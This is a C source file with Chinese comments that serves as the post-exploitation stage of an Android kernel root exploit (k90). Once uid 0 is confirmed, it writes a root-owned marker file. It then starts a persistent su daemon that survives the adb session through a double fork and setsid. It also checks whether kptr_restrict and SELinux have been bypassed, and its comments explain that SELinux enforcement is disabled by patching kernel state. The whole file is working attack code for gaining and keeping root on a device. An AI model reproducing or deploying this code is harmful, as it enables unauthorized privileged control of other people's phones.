/*
 * k90_post.c —— 后利用落地层
 *
 * 只做四件事，顺序不能变：
 *   1. 确认 uid==0（内核 cred 真的改了，不是只改了 userspace 的 getuid 返回值）
 *   2. 写 marker，属主天然是 root —— 这是外部唯一可信的判活信号
 *   3. 起 su_min 守护，脱离 adb 会话（双 fork + setsid，父进程退出不影响它）
 *   4. 打印能力清单，供 harness 判定
 *
 * 关于 SELinux：这里不去写 /sys/fs/selinux/enforce。shell 域即使 uid=0 也缺
 * CAP_MAC_ADMIN，写这个文件必被 avc 拒绝。关 SELinux 必须在**内核上下文**里
 * 直接改 selinux_state.enforcing，属于内核补丁的一部分，不属于这一层。
 */
#define _GNU_SOURCE
#include "k90_post.h"

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#define MARKER "/data/local/tmp/.k90root"
#define SU_BIN "/data/local/tmp/su_min"
#define SU_SOCK "/data/local/tmp/.k90d"

static int write_file(const char *path, const char *data, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (fd < 0)
        return -1;
    size_t len = strlen(data);
    ssize_t w = write(fd, data, len);
    close(fd);
    return (w == (ssize_t)len) ? 0 : -1;
}

static int read_first_line(const char *path, char *buf, size_t cap)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    ssize_t n = read(fd, buf, cap - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    char *nl = strchr(buf, '\n');
    if (nl)
        *nl = 0;
    return 0;
}

int k90_alive(void)
{
    char b[64];
    if (read_first_line(MARKER, b, sizeof(b)) != 0)
        return 0;
    /* kallsyms 第一行的高位不再是 0 说明 kptr_restrict 已被内核补丁绕过，
       这是「补丁还在内存里」最省事的判据，不需要额外符号 */
    char k[128];
    if (read_first_line("/proc/kallsyms", k, sizeof(k)) == 0 && strncmp(k, "0000000000000000", 16) != 0)
        return 1;
    return access(SU_SOCK, F_OK) == 0;
}

int k90_post(void)
{
    char b[256];

    if (getuid() != 0)
        return -1;

    /* marker 内容和属主一起构成证据链：shell 进程写不出 root 属主的文件 */
    if (write_file(MARKER, "k90 ok\n", 0600) != 0)
        return -1;
    chown(MARKER, 0, 0);

    /* 守护进程双 fork 脱离控制终端：adb 断开、框架重启都不影响它 */
    pid_t pid = fork();
    if (pid == 0) {
        setsid();
        pid_t pid2 = fork();
        if (pid2 == 0) {
            int devnull = open("/dev/null", O_RDWR);
            if (devnull >= 0) {
                dup2(devnull, STDIN_FILENO);
                dup2(devnull, STDOUT_FILENO);
                dup2(devnull, STDERR_FILENO);
                if (devnull > 2)
                    close(devnull);
            }
            execl(SU_BIN, "su_min", "--serve", "--sock", SU_SOCK, (char *)NULL);
            _exit(127);
        }
        _exit(0);
    }
    if (pid > 0)
        waitpid(pid, NULL, 0);
    usleep(200 * 1000); /* 给守护 200ms 起监听，后面客户端连不上会误判 */

    /* 能力清单：uid 对了不等于可用，逐项打出来 */
    puts("[k90_post]");
    printf("  uid=%d euid=%d\n", getuid(), geteuid());

    if (read_first_line("/proc/sys/kernel/kptr_restrict", b, sizeof(b)) == 0)
        printf("  kptr_restrict=%s\n", b);
    else
        printf("  kptr_restrict=<denied: 内核补丁未绕过该检查>\n");

    if (read_first_line("/sys/fs/selinux/enforce", b, sizeof(b)) == 0)
        printf("  selinux enforce=%s\n", b);
    else
        printf("  selinux=<denied: 仍在 enforcing，需在内核态改 selinux_state>\n");

    printf("  su_sock=%s %s\n", SU_SOCK,
           access(SU_SOCK, F_OK) == 0 ? "ready" : "MISSING");
    fflush(stdout);

    return (access(SU_SOCK, F_OK) == 0) ? 0 : -1;
}
